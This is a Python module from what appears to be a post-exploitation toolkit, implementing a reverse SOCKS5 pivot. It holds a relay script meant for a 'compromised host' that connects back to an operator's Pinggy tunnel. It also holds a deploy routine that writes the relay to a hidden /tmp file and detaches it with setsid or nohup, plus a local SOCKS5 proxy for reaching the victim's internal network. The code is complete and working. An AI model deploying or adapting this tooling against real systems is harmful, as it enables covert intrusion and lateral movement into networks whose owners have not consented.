"""Reverse SOCKS5 pivot: local SOCKS5 proxy over a second Pinggy tunnel."""

from __future__ import annotations

import contextlib
import secrets
import select
import shlex
import socket
import ssl
import threading
import time
from collections import deque
from dataclasses import dataclass

from .shells import ShellSession, ensure_tls_context
from .stores import AUDIT, utc_iso
from .tunnels import Tunnel, TunnelManager, TunnelSpec

PIVOT_TRANSPORTS = ("tcp", "tls")
_MAX_LINE_BYTES = 1024
_SOCKS_REPLY_OK = b"\x05\x00\x00\x01\x00\x00\x00\x00\x00\x00"


def _socks_failure(code: int) -> bytes:
    return b"\x05" + bytes([code]) + b"\x00\x01\x00\x00\x00\x00\x00\x00"


def _recv_exact(sock: socket.socket, count: int) -> bytes:
    chunks = bytearray()
    while len(chunks) < count:
        data = sock.recv(count - len(chunks))
        if not data:
            raise OSError("connection closed during SOCKS handshake")
        chunks.extend(data)
    return bytes(chunks)


def _recv_line(sock: socket.socket, limit: int = _MAX_LINE_BYTES) -> bytes:
    line = bytearray()
    while len(line) < limit:
        char = sock.recv(1)
        if not char:
            return bytes(line)
        if char == b"\n":
            break
        line.extend(char)
    return bytes(line)


def _pipe(src: socket.socket, dst: socket.socket, on_bytes=None) -> None:
    try:
        while True:
            block = src.recv(65536)
            if not block:
                break
            dst.sendall(block)
            if on_bytes is not None:
                on_bytes(len(block))
    except OSError:
        pass
    with contextlib.suppress(OSError):
        dst.shutdown(socket.SHUT_WR)


# --------------------------------------------------------------------------
# Target-side relay (deployed on the compromised host)
# --------------------------------------------------------------------------
RELAY_SCRIPT = """\
import socket, ssl, sys, threading, time

HOST = sys.argv[1]
PORT = int(sys.argv[2])
TOKEN = sys.argv[3]
LANES = int(sys.argv[4]) if len(sys.argv) > 4 else 3
USE_TLS = len(sys.argv) > 5 and sys.argv[5] == "1"
_STOP = threading.Event()


def recv_line(sock, buf):
    while b"\\n" not in buf[0]:
        chunk = sock.recv(4096)
        if not chunk:
            return None
        buf[0] += chunk
    line, rest = buf[0].split(b"\\n", 1)
    buf[0] = rest
    return line


def pipe(src, dst):
    try:
        while not _STOP.is_set():
            data = src.recv(65536)
            if not data:
                break
            dst.sendall(data)
    except OSError:
        pass
    try:
        dst.shutdown(socket.SHUT_WR)
    except OSError:
        pass


def lane():
    while not _STOP.is_set():
        sock = None
        upstream = None
        try:
            sock = socket.create_connection((HOST, PORT), timeout=15)
            if USE_TLS:
                sock = ssl._create_unverified_context().wrap_socket(
                    sock, server_hostname=HOST
                )
            sock.settimeout(None)
            buf = [b""]
            sock.sendall(("PGXPIVOT 1 " + TOKEN + "\\n").encode())
            line = recv_line(sock, buf)
            if line is None or not line.startswith(b"CONNECT "):
                raise OSError("request line missing")
            parts = line.decode("ascii", "replace").strip().split()
            target_host, target_port = parts[1], int(parts[2])
            try:
                upstream = socket.create_connection((target_host, target_port), timeout=15)
            except OSError as exc:
                sock.sendall(("ERR " + str(exc)[:120] + "\\n").encode())
                sock.close()
                sock = None
                continue
            upstream.settimeout(None)
            sock.sendall(b"OK\\n")
            if buf[0]:
                upstream.sendall(buf[0])
                buf[0] = b""
            workers = [
                threading.Thread(target=pipe, args=(sock, upstream), daemon=True),
                threading.Thread(target=pipe, args=(upstream, sock), daemon=True),
            ]
            for worker in workers:
                worker.start()
            for worker in workers:
                worker.join()
        except (OSError, ValueError, IndexError):
            time.sleep(1)
        finally:
            for item in (sock, upstream):
                if item is not None:
                    try:
                        item.close()
                    except OSError:
                        pass


threads = [threading.Thread(target=lane, daemon=True) for _ in range(max(1, LANES))]
for thread in threads:
    thread.start()
for thread in threads:
    thread.join()
"""


def build_relay_deploy_script(
    host: str,
    port: int,
    token: str,
    lanes: int,
    remote_path: str,
    *,
    transport: str = "tcp",
) -> str:
    """Shell script that writes the relay and detaches it on the target."""
    tls_flag = "1" if transport == "tls" else "0"
    args = " ".join(
        shlex.quote(value)
        for value in (host, str(port), token, str(max(1, min(lanes, 16))), tls_flag)
    )
    quoted_path = shlex.quote(remote_path)
    return (
        f"cat > {quoted_path} <<'PGXRELAY'\n"
        f"{RELAY_SCRIPT}"
        "PGXRELAY\n"
        "if command -v setsid >/dev/null 2>&1; then\n"
        f"  setsid python3 {quoted_path} {args} >/dev/null 2>&1 </dev/null &\n"
        "else\n"
        f"  nohup python3 {quoted_path} {args} >/dev/null 2>&1 </dev/null &\n"
        "fi\n"
    )


# --------------------------------------------------------------------------
# Local pivot endpoint: data listener + SOCKS5 proxy
# --------------------------------------------------------------------------
class PivotEndpoint:
    """Loopback data listener for relay lanes plus a loopback SOCKS5 proxy."""

    def __init__(
        self,
        token: str,
        *,
        socks_port: int = 0,
        encrypted: bool = False,
        connect_timeout: float = 20.0,
        handshake_timeout: float = 10.0,
    ) -> None:
        self.token = token
        self.encrypted = encrypted
        self.connect_timeout = connect_timeout
        self._handshake_timeout = handshake_timeout
        self._stop = threading.Event()
        self._socks_sockets = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._data_sockets = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._close_listen = False
        try:
            for listener in (self._socks_sockets, self._data_sockets):
                listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                listener.bind(("127.0.0.1", 0))
                listener.listen(64)
                listener.settimeout(0.5)
        except OSError:
            self._socks_sockets.close()
            self._data_sockets.close()
            raise
        self.socks_port = self._socks_sockets.getsockname()[1]
        self.data_port = self._data_sockets.getsockname()[1]
        self._context = ensure_tls_context() if encrypted else None
        self._lane_cond = threading.Condition()
        self._lanes: deque[tuple[socket.socket, float]] = deque()
        self._socket_lock = threading.Lock()
        self._tracked: set[socket.socket] = set()
        self._stats_lock = threading.Lock()
        self.socks_connections = 0
        self.active_socks = 0
        self.lane_connections = 0
        self.rejected_lanes = 0
        self.errors = 0
        self.last_error = ""
        self.bytes_client_to_target = 0
        self.bytes_target_to_client = 0
        self._socks_thread = threading.Thread(
            target=self._socks_loop, name="pivot-socks", daemon=True
        )
        self._data_thread = threading.Thread(target=self._data_loop, name="pivot-data", daemon=True)
        self._socks_thread.start()
        self._data_thread.start()

    # -- lifecycle ---------------------------------------------------------
    def _close_quietly(self, sock: socket.socket | None) -> None:
        if sock is None:
            return
        with self._socket_lock:
            self._tracked.discard(sock)
        with contextlib.suppress(OSError):
            sock.close()

    def _track(self, sock: socket.socket) -> None:
        with self._socket_lock:
            self._tracked.add(sock)

    def stop(self) -> None:
        self._stop.set()
        for listener in (self._socks_sockets, self._data_sockets):
            with contextlib.suppress(OSError):
                listener.shutdown(socket.SHUT_RDWR)
            with contextlib.suppress(OSError):
                listener.close()
        with self._lane_cond:
            while self._lanes:
                _conn, _at = self._lanes.popleft()
                self._close_quietly(_conn)
            self._lane_cond.notify_all()
        with self._socket_lock:
            tracked = list(self._tracked)
        for sock in tracked:
            self._close_quietly(sock)
        for thread in (self._socks_thread, self._data_thread):
            if thread.is_alive():
                thread.join(timeout=3)

    # -- data listener (target relay lanes) --------------------------------
    def _data_loop(self) -> None:
        while not self._stop.is_set():
            try:
                connection, _address = self._data_sockets.accept()
            except TimeoutError:
                continue
            except OSError:
                break
            connection.settimeout(None)
            threading.Thread(
                target=self._register_lane,
                args=(connection,),
                name="pivot-lane-handshake",
                daemon=True,
            ).start()

    def _register_lane(self, raw: socket.socket) -> None:
        self._track(raw)
        active: socket.socket = raw
        try:
            raw.settimeout(self._handshake_timeout)
            if self._context is not None:
                active = self._context.wrap_socket(raw, server_side=True)
                with self._socket_lock:
                    self._tracked.discard(raw)
                self._track(active)
            active.settimeout(self._handshake_timeout)
            line = _recv_line(active).decode("ascii", "replace").strip()
            expected = f"PGXPIVOT 1 {self.token}"
            if line != expected:
                with self._stats_lock:
                    self.rejected_lanes += 1
                self._close_quietly(active)
                return
            active.settimeout(None)
            with self._stats_lock:
                self.lane_connections += 1
            with self._lane_cond:
                if self._stop.is_set():
                    self._close_quietly(active)
                    return
                self._lanes.append((active, time.time()))
                self._lane_cond.notify_all()
        except (OSError, ssl.SSLError):
            self._close_quietly(active)

    def ready_lanes(self) -> int:
        with self._lane_cond:
            return len(self._lanes)

    def wait_for_lane(self, timeout: float) -> bool:
        deadline = time.monotonic() + max(0.0, timeout)
        with self._lane_cond:
            while not self._lanes:
                if self._stop.is_set():
                    return False
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    return False
                self._lane_cond.wait(min(remaining, 0.2))
            return True

    def _acquire_lane(self, timeout: float) -> socket.socket:
        deadline = time.monotonic() + max(0.0, timeout)
        with self._lane_cond:
            while True:
                while self._lanes:
                    connection, _added_at = self._lanes.popleft()
                    closed = False
                    try:
                        readable, _, _ = select.select([connection], [], [], 0)
                        if readable:
                            closed = connection.recv(1) == b""
                    except (OSError, ssl.SSLError, ValueError):
                        closed = True
                    if not closed:
                        return connection
                    self._close_quietly(connection)
                if self._stop.is_set():
                    raise RuntimeError("pivot is stopping")
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    raise RuntimeError("no pivot lane available; target relay is not connected")
                self._lane_cond.wait(min(remaining, 0.2))

    # -- SOCKS5 server -----------------------------------------------------
    def _socks_loop(self) -> None:
        while not self._stop.is_set():
            try:
                client, _address = self._socks_sockets.accept()
            except TimeoutError:
                continue
            except OSError:
                break
            client.settimeout(None)
            self._track(client)
            threading.Thread(
                target=self._handle_socks,
                args=(client,),
                name="pivot-socks-client",
                daemon=True,
            ).start()

    def _socks_reply(self, client: socket.socket, code: int) -> None:
        with contextlib.suppress(OSError):
            client.sendall(_SOCKS_REPLY_OK if code == 0 else _socks_failure(code))

    def _handle_socks(self, client: socket.socket) -> None:
        with self._stats_lock:
            self.socks_connections += 1
            self.active_socks += 1
        try:
            client.settimeout(15)
            greeting = _recv_exact(client, 2)
            if greeting[0] != 5:
                return
            methods = _recv_exact(client, greeting[1])
            if b"\x00" not in methods:
                with contextlib.suppress(OSError):
                    client.sendall(b"\x05\xff")
                return
            client.sendall(b"\x05\x00")
            header = _recv_exact(client, 4)
            if header[0] != 5 or header[1] != 1:
                self._socks_reply(client, 0x07)
                return
            address_type = header[3]
            if address_type == 1:
                host = socket.inet_ntoa(_recv_exact(client, 4))
            elif address_type == 3:
                length = _recv_exact(client, 1)[0]
                host = _recv_exact(client, length).decode("ascii", "replace")
            elif address_type == 4:
                host = socket.inet_ntop(socket.AF_INET6, _recv_exact(client, 16))
            else:
                self._socks_reply(client, 0x08)
                return
            port = int.from_bytes(_recv_exact(client, 2), "big")
            if (
                not host
                or any(char.isspace() or ord(char) < 32 for char in host)
                or not 1 <= port <= 65535
            ):
                self._socks_reply(client, 0x01)
                return
            try:
                self._open_and_bridge(client, host, port)
            except OSError:
                self._socks_reply(client, 0x01)
                raise
        except OSError:
            with self._stats_lock:
                self.errors += 1
        finally:
            self._close_quietly(client)
            with self._stats_lock:
                self.active_socks -= 1

    def _open_and_bridge(self, client: socket.socket, host: str, port: int) -> None:
        deadline = time.monotonic() + self.connect_timeout
        lane: socket.socket | None = None
        last_error = "no pivot lane available"
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            try:
                lane = self._acquire_lane(remaining)
            except RuntimeError as exc:
                last_error = str(exc)
                break
            self._track(lane)
            try:
                lane.settimeout(15)
                lane.sendall(f"CONNECT {host} {port}\n".encode())
                reply = _recv_line(lane).decode("ascii", "replace").strip()
            except OSError as exc:
                last_error = str(exc)
                self._close_quietly(lane)
                lane = None
                continue
            if reply == "OK":
                lane.settimeout(None)
                break
            self._close_quietly(lane)
            lane = None
            if reply.startswith("ERR"):
                last_error = reply[3:].strip() or "target relay refused the connection"
                with self._stats_lock:
                    self.errors += 1
                    self.last_error = last_error
                self._socks_reply(client, 0x01)
                return
            last_error = "relay closed before replying"
        if lane is None:
            with self._stats_lock:
                self.errors += 1
                self.last_error = last_error
            self._socks_reply(client, 0x01)
            return
        client.settimeout(None)
        self._socks_reply(client, 0x00)

        def count_out(amount: int) -> None:
            with self._stats_lock:
                self.bytes_client_to_target += amount

        def count_in(amount: int) -> None:
            with self._stats_lock:
                self.bytes_target_to_client += amount

        workers = [
            threading.Thread(target=_pipe, args=(client, lane, count_out), daemon=True),
            threading.Thread(target=_pipe, args=(lane, client, count_in), daemon=True),
        ]
        for worker in workers:
            worker.start()
        for worker in workers:
            worker.join()
        self._close_quietly(lane)

    def stats(self) -> dict[str, object]:
        with self._stats_lock:
            return {
                "socks_connections": self.socks_connections,
                "active_socks": self.active_socks,
                "lane_connections": self.lane_connections,
                "lanes_ready": self.ready_lanes(),
                "rejected_lanes": self.rejected_lanes,
                "errors": self.errors,
                "last_error": self.last_error,
                "bytes_client_to_target": self.bytes_client_to_target,
                "bytes_target_to_client": self.bytes_target_to_client,
            }


# --------------------------------------------------------------------------
# Pivot lifecycle
# --------------------------------------------------------------------------
@dataclass
class Pivot:
    id: str
    session_id: str
    transport: str
    lanes: int
    endpoint: PivotEndpoint
    tunnel: Tunnel
    remote_script_path: str
    deploy_script: str
    created_at: float
    deployed: bool
    public_endpoint: dict[str, object] | None

    def snapshot(self) -> dict[str, object]:
        return {
            "pivot_id": self.id,
            "session_id": self.session_id,
            "transport": self.transport,
            "encrypted": self.transport == "tls",
            "lanes_expected": self.lanes,
            "lanes_ready": self.endpoint.ready_lanes(),
            "socks5": f"socks5h://127.0.0.1:{self.endpoint.socks_port}",
            "socks5_host": "127.0.0.1",
            "socks5_port": self.endpoint.socks_port,
            "data_port": self.endpoint.data_port,
            "public_endpoint": self.public_endpoint,
            "tunnel_id": self.tunnel.id,
            "tunnel": self.tunnel.snapshot(),
            "remote_script_path": self.remote_script_path,
            "deployed": self.deployed,
            "created_at": utc_iso(self.created_at),
            "stats": self.endpoint.stats(),
            "usage_hint": "proxychains4 -q curl http://internal.host/  # or configure socks5h://127.0.0.1:port",
        }


class PivotManager:
    def __init__(self, tunnels: TunnelManager) -> None:
        self._tunnels = tunnels
        self._pivots: dict[str, Pivot] = {}
        self._lock = threading.Lock()

    def start(
        self,
        session: ShellSession,
        *,
        transport: str = "tcp",
        pinggy_token: str | None = None,
        lanes: int = 3,
        local_socks_port: int = 0,
        auto_deploy: bool = True,
        shell: str = "posix",
        deploy_wait_seconds: float = 8.0,
        wait_seconds: float = 25.0,
    ) -> Pivot:
        if transport not in PIVOT_TRANSPORTS:
            raise ValueError(f"transport must be one of {PIVOT_TRANSPORTS}")
        if shell != "posix":
            raise ValueError("pivot auto-deploy supports posix sessions with python3 only")
        pivot_id = "pv-" + secrets.token_hex(3)
        token = secrets.token_urlsafe(18)
        endpoint = PivotEndpoint(
            token=token, socks_port=local_socks_port, encrypted=(transport == "tls")
        )
        tunnel: Tunnel | None = None
        try:
            tunnel = self._tunnels.start(
                TunnelSpec(kind=transport, local_port=endpoint.data_port, token=pinggy_token),
                auto_reconnect=True,
                wait_seconds=wait_seconds,
            )
            public_endpoint = tunnel.wait_for_endpoint(max(1.0, wait_seconds))
            if public_endpoint is None:
                recent = tunnel.snapshot()["recent_lines"]
                raise RuntimeError(
                    "pivot tunnel did not publish an endpoint: "
                    + "; ".join(str(line) for line in recent[-4:])
                )
            host = str(public_endpoint["host"])
            port = int(public_endpoint["port"])
            remote_path = f"/tmp/.pgxpivot_{pivot_id}.py"
            deploy_script = build_relay_deploy_script(
                host,
                port,
                token,
                lanes,
                remote_path,
                transport=transport,
            )
            deployed = False
            if auto_deploy:
                result = session.run_script(deploy_script, timeout=30, shell="posix")
                if result.get("timed_out") or result.get("session_closed"):
                    raise RuntimeError("pivot deploy script did not complete on the target")
                if result.get("exit_code") not in (None, 0):
                    raise RuntimeError(
                        f"pivot deploy failed with exit {result.get('exit_code')}: "
                        f"{str(result.get('output', '')).strip()[:300]}"
                    )
                if not endpoint.wait_for_lane(deploy_wait_seconds):
                    raise RuntimeError(
                        "pivot relay did not call back; ensure python3 exists on the target "
                        "and outbound access to the pivot endpoint is allowed "
                        f"({host}:{port})"
                    )
                deployed = True
            pivot = Pivot(
                id=pivot_id,
                session_id=session.id,
                transport=transport,
                lanes=max(1, min(lanes, 16)),
                endpoint=endpoint,
                tunnel=tunnel,
                remote_script_path=remote_path,
                deploy_script=deploy_script,
                created_at=time.time(),
                deployed=deployed,
                public_endpoint=public_endpoint,
            )
            with self._lock:
                self._pivots[pivot_id] = pivot
            AUDIT.record(
                "pivot_start",
                pivot_id=pivot_id,
                session_id=session.id,
                transport=transport,
                lanes=lanes,
                socks_port=endpoint.socks_port,
                public_endpoint=public_endpoint,
                deployed=deployed,
            )
            return pivot
        except Exception:
            with contextlib.suppress(Exception):
                endpoint.stop()
            if tunnel is not None:
                with contextlib.suppress(Exception):
                    self._tunnels.stop(tunnel.id)
            raise

    def get(self, pivot_id: str) -> Pivot:
        with self._lock:
            pivot = self._pivots.get(pivot_id)
        if pivot is None:
            raise KeyError(f"unknown pivot_id {pivot_id!r}")
        return pivot

    def stop(self, pivot_id: str) -> dict[str, object]:
        pivot = self.get(pivot_id)
        snapshot = pivot.snapshot()
        pivot.endpoint.stop()
        with contextlib.suppress(Exception):
            self._tunnels.stop(pivot.tunnel.id)
        with self._lock:
            self._pivots.pop(pivot_id, None)
        AUDIT.record("pivot_stop", pivot_id=pivot_id)
        result = dict(snapshot)
        result["state"] = "stopped"
        return result

    def list(self) -> list[dict[str, object]]:
        with self._lock:
            pivots = list(self._pivots.values())
        return [pivot.snapshot() for pivot in pivots]

    def shutdown(self) -> int:
        with self._lock:
            pivots = list(self._pivots.values())
            self._pivots.clear()
        for pivot in pivots:
            with contextlib.suppress(Exception):
                pivot.endpoint.stop()
            with contextlib.suppress(Exception):
                self._tunnels.stop(pivot.tunnel.id)
            AUDIT.record("pivot_stop", pivot_id=pivot.id, via="shutdown")
        return len(pivots)
